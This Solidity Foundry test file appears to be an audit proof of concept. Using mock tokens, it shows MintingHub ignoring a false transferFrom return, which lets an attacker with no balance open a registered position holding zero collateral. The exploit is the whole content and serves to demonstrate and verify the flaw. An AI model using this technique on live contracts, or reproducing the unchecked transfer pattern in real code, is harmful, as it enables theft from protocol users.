// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test, console2} from "forge-std/Test.sol";
import {MintingHub} from "../contracts/MintingHub.sol";

/// @notice Simulates a non-standard ERC20 token that returns false instead of reverting on failed transferFrom
contract MockFalseERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (balanceOf[from] < amount || allowance[from][msg.sender] < amount) {
            return false;
        }
        balanceOf[from] -= amount;
        allowance[from][msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @notice Minimal ZCHF mock to isolate unchecked transferFrom in MintingHub
contract MockZCHF {
    address public reserve = address(0xBEEF);
    mapping(address => bool) public isRegisteredPosition;

    function registerPosition(address pos) external {
        isRegisteredPosition[pos] = true;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }
}

/// @notice Minimal PositionFactory mock matching the 11-parameter signature in MintingHub.sol
contract MockPositionFactory {
    address public constant CREATED_POSITION = address(0x1337);

    function createNewPosition(
        address,
        address,
        address,
        uint256,
        uint256,
        uint256,
        uint256,
        uint256,
        uint32,
        uint256,
        uint32
    ) external pure returns (address) {
        return CREATED_POSITION;
    }
}

contract MintingHubUncheckedTransferTest is Test {
    MintingHub internal mintingHub;
    MockZCHF internal zchf;
    MockPositionFactory internal factory;
    MockFalseERC20 internal collateral;

    address internal attacker = makeAddr("attacker");

    function setUp() public {
        zchf = new MockZCHF();
        factory = new MockPositionFactory();
        collateral = new MockFalseERC20();
        mintingHub = new MintingHub(address(zchf), address(factory));
    }

    function test_UncheckedReturnValueAllowsZeroCollateralPosition() public {
        uint256 minCollateral = 100 ether;
        uint256 initialCollateral = 100 ether;

        // Attacker has 0 collateral balance and 0 allowance
        assertEq(collateral.balanceOf(attacker), 0);
        assertEq(collateral.allowance(attacker, address(mintingHub)), 0);

        vm.prank(attacker);
        address pos = mintingHub.openPosition(
            address(collateral),
            minCollateral,
            initialCollateral,
            1000 ether, // _mintingMaximum
            30 days,    // _expirationSeconds
            1 days,     // _challengeSeconds
            100,        // _mintingFeePPM
            1 ether,    // _liqPrice
            1000        // _reservePPM
        );

        console2.log("Registered Position Address:", pos);
        console2.log("Collateral inside Position :", collateral.balanceOf(pos));

        // Proof: Position is created and registered despite 0 collateral transferred
        assertEq(pos, factory.CREATED_POSITION());
        assertTrue(zchf.isRegisteredPosition(pos), "Position should be registered in ZCHF");
        assertEq(collateral.balanceOf(pos), 0, "Position received 0 collateral because false return was ignored");
    }
}
